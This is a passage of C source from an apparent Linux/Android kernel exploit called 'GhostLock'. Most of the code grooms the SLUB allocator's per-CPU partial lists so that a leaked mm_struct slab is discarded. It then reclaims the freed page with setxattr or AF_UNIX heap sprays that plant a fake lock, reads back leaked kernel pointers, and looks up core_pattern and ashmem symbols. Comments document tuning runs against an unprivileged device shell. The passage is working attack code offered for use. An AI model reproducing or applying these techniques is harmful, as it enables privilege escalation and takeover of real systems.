#ifdef GL_NO_SHRINK
    /* Drop every active_mm borrow BEFORE the leaker dies.
     *
     * free_mm() is executed by the LAST mmdrop(), and that call is also the
     * target slab's first free, i.e. its freeze -- onto whichever cpu runs it.
     * A borrow held by some other cpu would therefore move the freeze off the
     * groom cpu and the drain here could never see the slab.  The leaker still
     * holds mm_users, so churning now cannot free the object yet; it only
     * clears the borrows while that is still harmless. */
    drop_active_mm();
    usleep(200000);
    drop_active_mm();
    printf("[reclaim] borrows churned before the kill\n");
    fflush(stdout);
#endif

#ifdef GL_NO_SHRINK
    /* Prefill the groom cpu's per-CPU partial chain, BEFORE anything is
     * frozen for the target.
     *
     * The target slab is still full and the leaker still holds its mm, so the
     * target is on no list and these pushes cannot touch it.  All they do is
     * raise the chain counter that put_cpu_partial() compares against
     * cpu_partial.  With GL_PREFILL pushes already there, the target's own
     * freeze becomes the last push before the drain and one further push
     * drains the chain -- with the target on it. */
    int dw_pre = 0;
    if (dw && dw_base >= 0) {
        for (int s = 0; s < GL_PREFILL && s < GL_DRAIN_SLABS; s++) {
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx <= 0 || idx >= dw_n || dw[idx] <= 0)
                continue;
            kill(dw[idx], SIGKILL);
            waitpid(dw[idx], NULL, 0);
            dw[idx] = -1;
            dw_pre++;
        }
        printf("[reclaim] prefill: %d push(es) on cpu %d before the freeze\n",
               dw_pre, GL_GROOM_CPU);
        fflush(stdout);
    }
#endif

#ifdef GL_NO_SHRINK
    /* Freeze the target slab with one of OUR objects, on this cpu.
     *
     * mm_struct's own free runs on whichever cpu performs the last mmdrop(),
     * which is not controllable: r8/r9/r10 all ended with cpu_slabs unchanged
     * after the kill, i.e. the freeze had landed on some other cpu's chain and
     * the drain here could never see it (pinning all 1025 leaker threads did
     * not help either).
     *
     * Freeing any object of the same FULL slab from a task pinned here freezes
     * the slab on THIS cpu's chain instead, deterministically.  The mm's own
     * free afterwards only adds to an already-frozen page, which does no list
     * work at all (mm/slub.c:3123 is false when was_frozen, so n stays NULL
     * and the function returns at 3172).
     */
    /* Which child shares the target slab?
     *
     * Fill order is pre[0], pre[1], ..., pre[pre_count-1], leaker, so the child
     * at slot k of the target slab is pre[pre_count-1-(s-1-k)] = pre[pre_count-s+k].
     * The freeze must use the child at slot 0, i.e. index pre_count - slot --
     * freezing pre[0] only works when the boundary scan put it in the same
     * slab, and with counters unavailable (device build) it does not.
     * Measured on gl-dsym-r6: with pre[0] the drain left partial=0, so
     * "!new.inuse && nr_partial >= min_partial" could never be satisfied. */
    size_t freeze_idx = 0;
#ifdef GL_FIXED_GEOM
    if (g_gl_slot > 0 && (size_t)g_gl_slot <= pre_count)
        freeze_idx = pre_count - (size_t)g_gl_slot;

    /* Phase A: drain whatever is already on this cpu's chain, so the target's
     * own freeze starts from a known-empty chain.  14 pushes of one free
     * object each makes pobjects exceed cpu_partial (13) and put_cpu_partial()
     * calls unfreeze_partials() before inserting the 15th page. */
    if (0) {
        int pushed = 0;
        for (int s = 0; s < GL_PREFILL + 1; s++) {
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                continue;
            kill(g_ballast[idx].pid, SIGKILL);
            waitpid(g_ballast[idx].pid, NULL, 0);
            g_ballast[idx].pid = -1;
            pushed++;
        }
        printf("[groom] phase A (pre-drain the chain): %d push(es)\n", pushed);
        fflush(stdout);
    }

    /* Populate the per-CPU partial chain without any slab counters.
     *
     * put_cpu_partial() drains only when the chain already holds more than
     * cpu_partial (13) pages, and a drain is what moves frozen pages -- and
     * discards the empty ones -- onto the node partial list.  The counter-based
     * groom gets this from the `dw` wave; here the ballast children serve: they
     * were forked in one long run, so child 1+36*s sits in a different slab for
     * every s.  Freeing one object in each of 13 of them fills the chain, the
     * target's own freeze becomes push 14, and one more push drains the chain
     * with the target on it. */
    {
        int pushes = 0;
        for (int s = 0; s < GL_FIXED_PREFILL; s++) {
            /* ballast slabs 0..GL_FIXED_PREFILL-1 */
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (idx >= g_ballast_n || !g_ballast || g_ballast[idx].pid <= 0)
                continue;
            kill(g_ballast[idx].pid, SIGKILL);
            waitpid(g_ballast[idx].pid, NULL, 0);
            g_ballast[idx].pid = -1;
            pushes++;
        }
        printf("[groom] fixed-geometry prefill: %d push(es) from ballast\n",
               pushes);
        fflush(stdout);
    }
#endif
    if (pre_count > 0 && pre[freeze_idx].pid > 0) {
        kill(pre[freeze_idx].pid, SIGKILL);
        waitpid(pre[freeze_idx].pid, NULL, 0);
        pre[freeze_idx].pid = -1;
        /* The object is only freed once the last reference goes: the parent
         * still holds /proc/<pid>/mem, and proc_mem_open() did mmgrab(), so
         * killing the task is not enough.  Closing the fd is the free, and it
         * must happen here on the groom cpu so the freeze lands on this cpu's
         * partial chain. */
        if (pre[freeze_idx].mem_fd >= 0) {
            close(pre[freeze_idx].mem_fd);
            pre[freeze_idx].mem_fd = -1;
        }
        printf("[reclaim] target slab frozen by pre[%zu] (slot=%ld) on cpu %d\n",
               freeze_idx, g_gl_slot, GL_GROOM_CPU);
        fflush(stdout);
#ifdef GL_FIXED_GEOM
        /* One more push: the pre-insertion chain count is now above cpu_partial,
         * so put_cpu_partial() drains -- taking the target page (frozen, still
         * non-empty) onto the node partial list, which is what makes the later
         * "empty it" free reach discard_slab(). */
        {
            int pushed = 0;
            for (int k = 0; k < GL_FIXED_DRAIN_PUSHES; k++) {
                /* the ballast slab right after the prefill window */
                size_t idx = 1 + (size_t)(GL_FIXED_PREFILL + k) * objects_per_slab;
                if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                    continue;
                kill(g_ballast[idx].pid, SIGKILL);
                waitpid(g_ballast[idx].pid, NULL, 0);
                g_ballast[idx].pid = -1;
                pushed++;
            }
            (void)pushed;
        }
#endif

        /* If one free did not move cpu_slabs, try two more of the target
         * slab: a slab that already had a free object never freezes again on a
         * later free (3123 is false), so a single silent free is enough to tell
         * us the slab was not full. */
        for (int extra = 1; extra <= 2 && extra < (int)pre_count; extra++) {
            if (pre[extra].pid <= 0)
                continue;
            kill(pre[extra].pid, SIGKILL);
            waitpid(pre[extra].pid, NULL, 0);
            pre[extra].pid = -1;
            if (pre[extra].mem_fd >= 0) {
                close(pre[extra].mem_fd);
                pre[extra].mem_fd = -1;
            }
            report_mm_cache("DIAG extra pre free (want +1 once)");
        }

        /* Discriminator: a wave child keeps no /proc/<pid>/mem fd, so killing
         * it frees its object immediately.  If THIS raises cpu_slabs while the
         * pre/post frees did not, the fd close is what is not freeing. */
        if (dw && dw_base >= 0) {
            int s = GL_PREFILL;
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx > 0 && idx < dw_n && dw[idx] > 0) {
                kill(dw[idx], SIGKILL);
                waitpid(dw[idx], NULL, 0);
                dw[idx] = -1;
                report_mm_cache("DIAG control: wave free (want +1)");
            }
        }

        /* Control: freeze a slab we know nothing else raced for -- the first
         * object of `post`, which sits in the slab right after the target.
         * If this control DOES raise cpu_slabs while the target did not, the
         * freeze machinery still works here and the target slab simply is not
         * full (fill order off by one).  If neither raises it, the free itself
         * is not happening. */
        if (objects_per_slab > 0 && post[0].pid > 0) {
            kill(post[0].pid, SIGKILL);
            waitpid(post[0].pid, NULL, 0);
            post[0].pid = -1;
            if (post[0].mem_fd >= 0) {
                close(post[0].mem_fd);
                post[0].mem_fd = -1;
            }
            report_mm_cache("DIAG control: post[0] freed (want +1)");
        }
    }
#endif

    if (leak.pid > 0) {
        /* Re-pin the leaker to the groom cpu BEFORE killing it.
         *
         * start_ksnitch_child() deliberately widens the leaker's affinity so
         * its 1024-thread pile can use every vCPU.  But the leaker is also the
         * task whose exit frees object 35 of the target slab, and that first
         * free is what FREEZES the slab -- onto whichever cpu runs it.  SLUB's
         * frozen list is per-cpu, so if the freeze lands somewhere other than
         * the groom cpu, the drain we fire later on the groom cpu never sees
         * the slab and it can never be discarded.  That is the last piece that
         * made the ported pipeline discard nothing at all. */
        int npin = pin_threads(leak.pid, GL_GROOM_CPU);
        printf("[reclaim] leaker: %d thread(s) pinned to cpu %d for its exit\n",
               npin, GL_GROOM_CPU);
        if (npin <= 0)
            perror("pin_threads (leaker)");
        fflush(stdout);
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
        leak.pid = -1;
    }
    if (leak.mem_fd >= 0) {
        close(leak.mem_fd);
        leak.mem_fd = -1;
    }
    /* Let the exit and the deferred mmput workqueue finish while the CPUs are
     * still held by our threads. */
    /* Now release every active_mm borrow so the mm object itself is freed and
     * the target slab can actually be emptied.  This no longer decides where
     * the freeze happened -- pre[0] did that -- but it does decide whether the
     * slab ever reaches inuse == 0. */
    usleep(50000);
    report_mm_cache("DIAG before churn (want cpu_slabs unchanged)");
    drop_active_mm();
    usleep(100000);
    drop_active_mm();
    report_mm_cache("DIAG after churn (want cpu_slabs unchanged)");

#ifdef GL_NO_SHRINK
    /* The target page is still frozen on this cpu's chain (the leaker's free
     * went into an already-frozen page, which does no list work), and the
     * mm_count references are gone, so its object is really free now.  This
     * push is the one that drains: the pre-insertion chain count already
     * exceeds cpu_partial, and the target page is on that chain.  Do it here,
     * as late as possible, so the page spends the churn frozen (immune to
     * acquire_slab) rather than sitting on the node list. */
    if (dw && dw_base >= 0) {
        for (int s = GL_PREFILL; s < GL_PREFILL + GL_DRAIN_PUSHES &&
                                 s < GL_DRAIN_SLABS; s++) {
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx <= 0 || idx >= dw_n || dw[idx] <= 0)
                continue;
            kill(dw[idx], SIGKILL);
            waitpid(dw[idx], NULL, 0);
            dw[idx] = -1;
            dw_fired++;
        }
        printf("[reclaim] drain push(es)=%d with the target on the chain\n",
               dw_fired);
        fflush(stdout);
    }
    report_mm_cache("DIAG after drain (target on node list)");
#endif

    /* DIAGNOSTIC: force every remaining active_mm borrow to be released.
     *
     * A CPU that switches from a user task to a kernel thread does
     * mmgrab(prev->active_mm) (kernel/sched/core.c:3634) and only drops it in
     * finish_task_switch() when THAT kernel thread is next switched out.  If it
     * is asleep, the reference survives indefinitely, which is exactly the
     * mm_users=0 / mm_count=1 state GDB keeps showing.
     *
     * Offlining a CPU migrates every task off it, so each one is switched out
     * and drops its borrow.  This is root-only (which is fine for a diagnostic);
     * the point is to decide whether the reclaim chain works once mm_count is
     * really zero. */
    if (g_offline_diag) {
        for (int cpu = 1; cpu < occ_cpu; cpu++) {
            char path[80];
            snprintf(path, sizeof path,
                     "/sys/devices/system/cpu/cpu%d/online", cpu);
            int fd = open(path, O_WRONLY);
            if (fd >= 0) {
                ssize_t w = write(fd, "0", 1);
                close(fd);
                if (w == 1)
                    printf("[diag] offlined cpu%d\n", cpu);
            }
        }
        usleep(300000);
    }

    /* The mm is only free once every CPU has switched away from it (see
     * drop_active_mm).  Do this BEFORE anything that could discard the slab, so
     * the last object is really gone when the discard check runs. */
    report_mm_cache("DIAG after leak close");

#ifdef GL_NO_SHRINK
    /* Now the target slab is frozen.  Free one object from each of the aligned
     * wave slabs: the 15th insertion drains the per-CPU chain, which moves the
     * target (still non-empty) onto the node partial list.  Only after that may
     * the target be emptied -- the blanket release does that, and it does it
     * first on purpose.
     *
     * Under GL_FIXED_GEOM there is no `dw` wave (its base comes from the slab
     * counters we do not have), so this block must run anyway -- otherwise the
     * whole empty+spray window is skipped and the device never even attempts
     * the reclaim (measured: dev-groom-r5..r8 printed "spray armed=1" and then
     * nothing, because this guard was false). */
#if defined(GL_FIXED_GEOM)
    if (1) {
#else
    if (dw && dw_base >= 0) {
#endif
        /* The drain above already moved the target slab (still non-empty) onto the node
         * partial list.  Emptying it NOW -- with nothing else released in
         * between -- is what makes its last free take the
         * "!new.inuse && n->nr_partial >= min_partial" path and discard it.
         * Deferring this to the blanket release later lets the chain state
         * change underneath us and the discard never happens. */
        /* Order matters: the discard happens inside the free that takes the
         * target slab to inuse == 0, and anything still allocating after that
         * point can take the freed order-3 block before the spray does.  So the
         * objects that are most likely to BE in the target slab are freed last,
         * immediately before the spray:
         *
         *   1. post  -- forked right after the leaker, so normally the NEXT
         *      slab (it fills the target slab's free slots only when the
         *      leaked object is not in the last slot, which is why low-slot
         *      runs used to never discard -- notes/EVIDENCE.md §九·四补);
         *   2. boundary -- the first object of the run, so it may be in the
         *      target slab or in the page before it;
         *   3. pre -- its TAIL is adjacent to the leaker, so the last frees of
         *      this loop are the target slab's own objects.  They end right
         *      before the spray. */
#ifdef GL_GROOM_ONLY
        {
            long z0 = zone_free_pages();
            g_zone0 = z0;
            printf("[groom-only] zone free pages at window start: %ld\n", z0);
            fflush(stdout);
        }
#endif
        /* Empty the TARGET page first, and nothing else.
         *
         * Every child that exits frees its mm and can allocate (page tables,
         * vm_area_structs), and any allocation of this cache pops the chain
         * head -- which is where the target page sits right after the drain.
         * Freeing the target page's own objects first, before the others, is
         * what keeps it on the node list until its last object goes. */
        {
            int hit = 0;
            /* Work out the slab's occupants from the ORDER of our own forks
             * instead of assuming they are all in pre[]/post[]: with the leaked
             * slot at 35 the page reaches back into the padding children, and
             * an index computed as pre_count - slot wraps around (measured on
             * gl-unixprobeq-r22: slot=35, only 31 of 36 objects released here).
             *
             * The sequence is: pad[0..pad_n-1], pre[0..pre_count-1], leaker A,
             * post[0..objects_per_slab-1].  A's position in it is
             * pad_n + (pre_count - 1) ... plus one, and the page spans
             * [A - slot, A + (objects_per_slab-1-slot)]. */
            long a_pos = (long)g_pad_n + (long)pre_count;   /* index of A */
            /* CONFIG_SLAB_FREELIST_RANDOM=y shuffles each new slab's freelist,
             * so the leaked slot is an object INDEX inside the page, not the
             * object's position in our fork sequence.  Cover the whole window
             * the page's 36 objects can occupy instead of guessing the order. */
            long first = a_pos - ((long)objects_per_slab - 1);
            long last = a_pos + ((long)objects_per_slab - 1);
            for (long k = first; k <= last; k++) {
                if (k == a_pos)
                    continue;               /* A is killed last, below */
                struct proc_ref *r = NULL;
                if (k >= 0 && k < (long)g_pad_n)
                    r = &g_pad[k];
                else if (k >= (long)g_pad_n &&
                         k < (long)g_pad_n + (long)pre_count)
                    r = &pre[k - (long)g_pad_n];
                else if (k > a_pos && k - a_pos - 1 < (long)objects_per_slab)
                    r = &post[k - a_pos - 1];
                if (r && r->pid > 0) {
                    kill(r->pid, SIGKILL);
                    waitpid(r->pid, NULL, 0);
                    r->pid = -1;
                    hit++;
                }
            }
            /* The leaker's own mm is the 36th object of that page: freeing it
             * LAST, still inside this tight block, is what makes the page
             * empty while it is on the node partial list.  Leaving it for the
             * later blanket release loses the page -- measured on
             * gl-unixprobeq-r20/r21, where only 33 of 36 objects went away
             * here and no discard followed. */
            if (leak.pid > 0) {
                kill(leak.pid, SIGKILL);
                waitpid(leak.pid, NULL, 0);
                leak.pid = -1;
                hit++;
            }
            (void)hit;
        }
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
        if (boundary.pid > 0) {
            kill(boundary.pid, SIGKILL);
            waitpid(boundary.pid, NULL, 0);
            boundary.pid = -1;
        }
        if (boundary.mem_fd >= 0) {
            close(boundary.mem_fd);
            boundary.mem_fd = -1;
        }
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
        /* Spray HERE, before any diagnostic.
         *
         * report_mm_cache() opens /proc/slabinfo, and a single open allocates a
         * struct file/dentry -- exactly enough to take the order-3 block we
         * just freed.  The reference implementation documents the same trap
         * ("no track_mm_page('drained') here: the tracefs open does a zeroed
         * order-3 kmalloc that steals the just-discarded page").  So the xattr
         * spray runs first and the counters are sampled afterwards. */
        if (g_xattr_armed) {
#ifdef GL_FORCE_UNIX_SPRAY
            int calls = 0;   /* device rehearsal: only the AF_UNIX path is usable */
#else
            int calls = xattr_spray(g_xattr_payload, XATTR_MAX_CALLS);
#endif
            long b3_before = buddy_order3();
            printf("[reclaim] tight spray: xattr=%d (order3 free before %ld)\n",
                   calls, b3_before);
            fflush(stdout);
            g_xattr_armed = 0;
            if (calls <= 0) {
                /* The device denies setxattr to the shell domain, so the 32 KiB
                 * order-3 allocation has to come from a datagram whose skb data
                 * area is order-3 (SPRAY_BYTES=32448, GL_SPRAY_ORDER3).
                 *
                 * Sent with sendmmsg() in batches: one send() per datagram
                 * makes the burst slow enough that other allocations can take
                 * the block that was just freed (measured: 448 datagrams issued
                 * one at a time missed on gl-unixprobeq-r11..r17, while the
                 * 256 setxattr() calls of the very same groom hit). */
                int sent = 0;
                struct mmsghdr mmsg[16];
                struct iovec iov[16];
                for (int i = 0; i < 16; i++) {
                    iov[i].iov_base = g_xattr_payload;
                    iov[i].iov_len = SPRAY_BYTES;
                    memset(&mmsg[i], 0, sizeof mmsg[i]);
                    mmsg[i].msg_hdr.msg_iov = &iov[i];
                    mmsg[i].msg_hdr.msg_iovlen = 1;
                }
                int sock = 0, idle = 0;
                while (sent < SPRAY_BURST_MAX && idle < (int)SPRAY_SOCKS) {
                    int *pair = spray_sockets[1][sock];
                    int want = SPRAY_BURST_MAX - sent;
                    if (want > 16)
                        want = 16;
                    int got = sendmmsg(pair[0], mmsg, want, MSG_DONTWAIT);
                    if (got <= 0) {
                        /* This socket's queue is full; move on instead of
                         * giving up -- one socket only holds ~14 of these. */
                        sock = (sock + 1) % SPRAY_SOCKS;
                        idle++;
                        continue;
                    }
                    sent += got;
                    idle = 0;
                    sock = (sock + 1) % SPRAY_SOCKS;
                }
                printf("[reclaim] tight spray: af_unix=%d (order-3 datagrams, "
                       "order3 free after %ld)\n", sent, buddy_order3());
                fflush(stdout);
            }
#ifdef GL_XATTR_READBACK
            /* Which of the 256 xattrs is the one backed by the discarded slab?
             *
             * On the device there are no slab counters to consult, so the
             * payload itself is the only witness: read every value back and
             * look for the page the kernel touched (the walk writes the owner
             * task into the fake lock's ->owner, and our marker is at payload
             * offset 0 = S+0x20, so the lock's owner is at 0x40+0x18=0x58).
             * Finding a canonical kernel pointer there proves both the reclaim
             * and that this xattr is the page we control. */
            {
                static unsigned char rb[XATTR_PAYLOAD];
                int hits = 0;
                for (int i = 0; i < calls && i < XATTR_MAX_CALLS; i++) {
                    char nm[32];
                    snprintf(nm, sizeof nm, "security.k%d", i);
#ifdef GL_MEMFD_XATTR
                    snprintf(nm, sizeof nm, "user.k%d", i);
                    ssize_t rn = fgetxattr(g_memfd, nm, rb, sizeof rb);
#else
                    ssize_t rn = getxattr(g_xattr_path[i], nm, rb, sizeof rb);
#endif
                    if (rn < 0x60)
                        continue;
                    uint64_t owner;
                    memcpy(&owner, rb + 0x58, 8);
                    if (owner >= 0xffff000000000000ull) {
                        printf("[reclaim] xattr readback: idx=%d owner=%#llx "
                               "marker=%#llx\n", i,
                               (unsigned long long)owner,
                               (unsigned long long)*(uint64_t *)rb);
                        hits++;
                    }
                }
                printf("[reclaim] xattr readback: %d page(s) carrying a kernel "
                       "pointer in fake lock->owner\n", hits);
                fflush(stdout);
            }
#endif
        }
        report_mm_cache("DIAG after target emptied (tight)");
#ifdef GL_FIXED_GEOM
        /* Final drain: a page that was frozen when it emptied does no list work
         * at all (mm/slub.c:3170-3172 returns early), and ___slab_alloc() can
         * even pop it back as c->page (2828-2832).  Pushing the chain past
         * cpu_partial once more makes unfreeze_partials() look at it again, and
         * there an empty page is handed to discard_slab() at 2442-2447 as long
         * as nr_partial >= min_partial -- which the earlier drain already
         * ensured. */
        {
            int pushed = 0;
            for (int k = 0; k < GL_FIXED_DRAIN_PUSHES; k++) {
                size_t idx = 1 +
                    (size_t)(GL_FIXED_PREFILL + GL_FIXED_DRAIN_PUSHES + k) *
                        objects_per_slab;
                if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                    continue;
                kill(g_ballast[idx].pid, SIGKILL);
                waitpid(g_ballast[idx].pid, NULL, 0);
                g_ballast[idx].pid = -1;
                pushed++;
            }
            printf("[groom] final drain pushes: %d\n", pushed);
            fflush(stdout);
            report_mm_cache("DIAG after final drain");
        }
#endif
#ifdef GL_GROOM_ONLY
        printf("[groom-only] zone free pages after the spray: %ld (delta %+ld; "
               "a discarded 32 KiB slab is +8)\n", zone_free_pages(),
               zone_free_pages() - g_zone0);
        fflush(stdout);
#endif
    }
#ifdef GL_GROOM_ONLY
    printf("[groom-only] done (zone samples were taken around the discard "
           "window)\n");
    fflush(stdout);
    _exit(0);
#endif
    __atomic_store_n(&g_occ_stop, 1, __ATOMIC_RELEASE);
    for (int i = 0; i < occ_made; i++)
        pthread_join(occ_tids[i], NULL);
    report_mm_cache("DIAG after seed drain");
#endif

    /* --- 2. Drain the per-CPU partial chain -------------------------------
     * Free one object from each of `SEED_SLABS` DIFFERENT seed slabs.  Each
     * free goes through put_cpu_partial(), and once the frozen chain exceeds
     * cpu_partial (13 for mm_struct) __unfreeze_partials() runs and moves
     * every frozen partial -- including the target slab that step 1 emptied --
     * to the node partial list, where discard_slab() can see it.
     *
     * Freeing several objects from the SAME slab would not do this: the chain
     * counts slabs, not objects, so the pobjects accounting would only ever
     * see one entry. */
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        struct proc_ref *second = &seeds[seed * objects_per_slab + 1];
        if (second->mem_fd >= 0) {
            close(second->mem_fd);
            second->mem_fd = -1;
        }
        /* Freeing an *object* is what pushes a slab onto the per-CPU partial
         * chain and can therefore trigger unfreeze_partials().  Closing the
         * parent's /proc/<pid>/mem fd does NOT free one: proc_mem_open() takes
         * its mmgrab once per open and mem_release() drops it only when the
         * LAST file reference goes, and the child itself is still alive and
         * still holds its own mm.  Measured consequence (work/diag/mmref-r4.txt
         * and the "DIAG after drain" line): cpu_slabs stayed at 6 across this
         * step, i.e. nothing was inserted, no drain ran, and the target slab --
         * already frozen because the leaker died in step 1 -- was never flushed
         * to the node partial list, so discard_slab() never saw it.
         *
         * Killing the object instead gives one genuine full -> partial
         * transition per seed slab, which is what the chain accounting counts. */
        if (second->pid > 0) {
            kill(second->pid, SIGKILL);
            waitpid(second->pid, NULL, 0);
            second->pid = -1;
        }
    }

    report_mm_cache("DIAG after drain");

    /* Blanket release: nothing of ours may still hold an mm_struct.
     *
     * GDB showed the target slab still owning a live mm_struct with comm
     * "exploit" after shrink (r50-take-r27.log: mm->owner -> pid 0x0ba3), so
     * some collection was still alive.  Rather than reason about which one --
     * held / pre / post / seeds / boundary / leak have different lifetimes and
     * that reasoning has already been wrong twice -- kill and close every
     * collection we own.  shrink() discards ANY fully-empty slab and does not
     * consult min_partial, so the partial-list saturation the seeds provided is
     * no longer needed by the time we get here. */
    /* ORDER MATTERS, and it is the opposite of the intuitive one.
     *
     * The leaker (object 35 of the target slab) was already killed in step 1,
     * so the target slab is one object short of full.  Its very next free --
     * whichever of boundary/pre goes first here -- takes it from "full" to
     * "partial", and __slab_free() FREEZES it onto the per-CPU chain at that
     * moment:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) { ... new.frozen = 1; }
     *
     * Every later free of that slab then hits `if (was_frozen) return;` and the
     * discard condition is never even evaluated.  So the slab can only be
     * dropped by a later unfreeze_partials() drain, and that drain has to
     * happen *after* the slab is empty.
     *
     * Freeing the bulk first (held, seeds) and the target last means the last
     * drain happens before the target is empty, and it survives -- measured:
     * mm_users = mm_count = 0 (so the last object really was released) yet
     * 38 slabs -> 14 and page S was still not ours.
     *
     * Hence: empty the target slab FIRST, so that the many insertions that the
     * bulk of the frees push onto the per-CPU chain perform the drain while the
     * target sits there empty and ready to be discarded. */
    kill_processes(pre, pre_count);
    close_process_fds(pre, pre_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
        boundary.pid = -1;
    }
    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
    report_mm_cache("DIAG target slab emptied first");

    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    kill_processes(post, objects_per_slab);
    close_process_fds(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    report_mm_cache("DIAG after blanket release");

#ifdef GL_HOLD_AFTER_RELEASE
    /* Observation window: everything that could hold an mm reference has been
     * released, and the spray has not run yet, so the leaked mm_struct is
     * either fully freed (mm_users == mm_count == 0) or pinned by exactly the
     * reference we need to find. */
    printf("[gdb] HOLD after release mm=%#llx page=%#llx\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page);
    fflush(stdout);
    sleep(GL_HOLD_AFTER_RELEASE);
#endif

#if defined(GL_NO_SHRINK) && GL_DRAIN_WAVES > 0
    /* Optional, OFF by default.
     *
     * The idea was to cycle put_cpu_partial()'s drain by forcing fresh slabs.
     * Measured (work/logs/noshrink2-r2.log) it does the opposite: the wave's own
     * mm_struct allocations refill the per-cpu chain, so slabs go 9 -> 21 and
     * cpu_slabs 3 -> 15 and then sit there, and -- worse -- a wave allocation
     * can take the very order-3 block we just discarded, which is the page we
     * need to reclaim.  The natural drain from the bulk release is the lever
     * that actually works; see notes/REAL-DEVICE-GOAL.md. */
    drain_waves(GL_DRAIN_WAVES, 432);
#endif

    /* The reliable discard lever on this kernel.
     *
     * __slab_free only discards when the freed slab is already unfrozen and on
     * the node partial list, and unfreeze_partials() only discards if
     * nr_partial >= min_partial.  Both conditions depend on which CPU's frozen
     * chain the slab happens to sit on, which is not controllable from
     * userspace.
     *
     * __kmem_cache_shrink() (mm/slub.c:4336) side-steps both: flush_all() runs
     * __flush_cpu_slab on every CPU (each calls unfreeze_partials), and the
     * node-partial pass then discards every slab with free == page->objects
     * *without* consulting min_partial.  An empty target slab therefore reaches
     * discard_slab() regardless of which CPU froze it. */
#ifdef GL_NO_SHRINK
    /* Device path: /sys/kernel/slab/mm_struct/shrink is mode 0200, so uid 2000
     * cannot use it.  It is not needed: mm/slub.c's put_cpu_partial() drains the
     * per-CPU partial chain once page->pobjects (one per slab that went
     * full -> partial) exceeds s->cpu_partial, and for a 896-byte object that
     * value is 13.  If >=14 whole slabs go empty on one CPU, unfreeze_partials()
     * then discard_slab()s the empty ones without consulting min_partial.
     * Measured unprivileged (work/logs/groom-r2.log): slabs 24 -> 15 after
     * fork/kill of 800 processes pinned to one CPU, no shrink write at all. */
    printf("[reclaim] shrink skipped (GL_NO_SHRINK): relying on the natural\n"
           "[reclaim] put_cpu_partial drain from the bulk fork/exit groom\n");
    fflush(stdout);
#else
    {
        int sfd = open("/sys/kernel/slab/mm_struct/shrink", O_WRONLY | O_CLOEXEC);
        if (sfd >= 0) {
            ssize_t w = write(sfd, "1", 1);
            close(sfd);
            printf("[reclaim] shrink write=%zd\n", w);
            fflush(stdout);
        } else {
            printf("[reclaim] shrink unavailable\n");
            fflush(stdout);
        }
    }
#endif
#ifdef GL_NO_SHRINK
    /* Release the drain wave HERE, i.e. before the spray.
     *
     * Measured (work/logs/noshrink2-r8.log): the wave's 1000+ frees are what
     * actually discards slabs -- the cache went 61 -> 9 -- but it used to
     * happen after the spray, so the freshly freed pages were handed out to
     * whatever else allocated and our setxattr never saw them.  Freeing the
     * wave first puts the discards inside the window the spray then fills. */
    if (dw) {
        for (int i = 0; i < dw_n; i++) {
            if (dw[i] > 0) {
                kill(dw[i], SIGKILL);
                waitpid(dw[i], NULL, 0);
                dw[i] = -1;
            }
        }
        report_mm_cache("DIAG after wave release (pre-spray)");
    }
#endif
    report_mm_cache("DIAG after shrink");



    /* Deliberately NO diagnostics here.
     *
     * Anything that opens a file allocates a struct file/dentry/inode, and the
     * window between "target slab discarded to buddy" and "our spray allocates"
     * is exactly the window that must stay allocation-free.  A single
     * /proc/slabinfo read here was enough to lose the page: the reference
     * implementation documents the same trap for its tracefs helper
     * (LIO util.c, "NO track_mm_page('drained') here: the call's tracefs open
     * does a zeroed order-3 kmalloc that steals the just-discarded leak page").
     * Counters are sampled after the spray instead. */

    /* The critical window: from here to the first setxattr(), nothing may
     * allocate.  Everything that needs memory (tmpfs mount, the 256 target
     * files, the payload buffer) was prepared before the leaker was released,
     * precisely so that this window contains only the allocations we want. */

    /* No diagnostics here: reading /proc/slabinfo opens a file, which allocates,
     * and this is the window that must stay clean.  The slab counters are
     * sampled after the spray instead. */
    int xattr_calls = 0;
    if (g_xattr_armed)
        xattr_calls = xattr_spray(g_xattr_payload, XATTR_MAX_CALLS);
    printf("[reclaim] order3 spray: armed=%d xattr=%d\n",
           g_xattr_armed, xattr_calls);
    fflush(stdout);

    /* Second attempt, in case the block stayed at order 0. */
    int burst_sends = 0;
    for (; burst_sends < SPRAY_BURST_MAX; burst_sends++)
        if (send_burst(aligned_payload) < 0)
            break;

    long dma_after_burst = cache_slabs("dma-kmalloc-4k");
    long mm_after_free = cache_slabs("mm_struct");
    report_mm_cache("after spray");
    printf("[gl] spray done, entering GhostLock stage\n");
    fflush(stdout);

#ifdef GL_HOLD_AFTER_SPRAY
    /* Diagnostic window: lets the host read S BEFORE the walk, which is the
     * only way to tell "reclaim missed" from "walk bug".  See
     * work/diag/oracle.gdb. */
    printf("[gdb] HOLD after spray target=%#llx\n",
           (unsigned long long)target_page);
    fflush(stdout);
    sleep(GL_HOLD_AFTER_SPRAY);
#endif

    /* Privileged setup.  These steps stand in for what the device already
     * provides (/dev/ashmem exists) and for the attacker staging a payload in a
     * world-writable directory.  Everything after the uid drop is unprivileged. */
    char ashmem_path[64] = "/dev/ashmem";
    if (gl_make_ashmem_node(ashmem_path, sizeof(ashmem_path)) != 0)
        printf("[gl] mknod %s: %s\n", ashmem_path, strerror(errno));
    if (gl_ksym("ashmem_misc", &g_gl_ashmem_misc) != 0 ||
        gl_ksym("core_pattern", &g_gl_core_pattern) != 0)
        printf("[gl] ashmem_misc/core_pattern lookup failed\n");
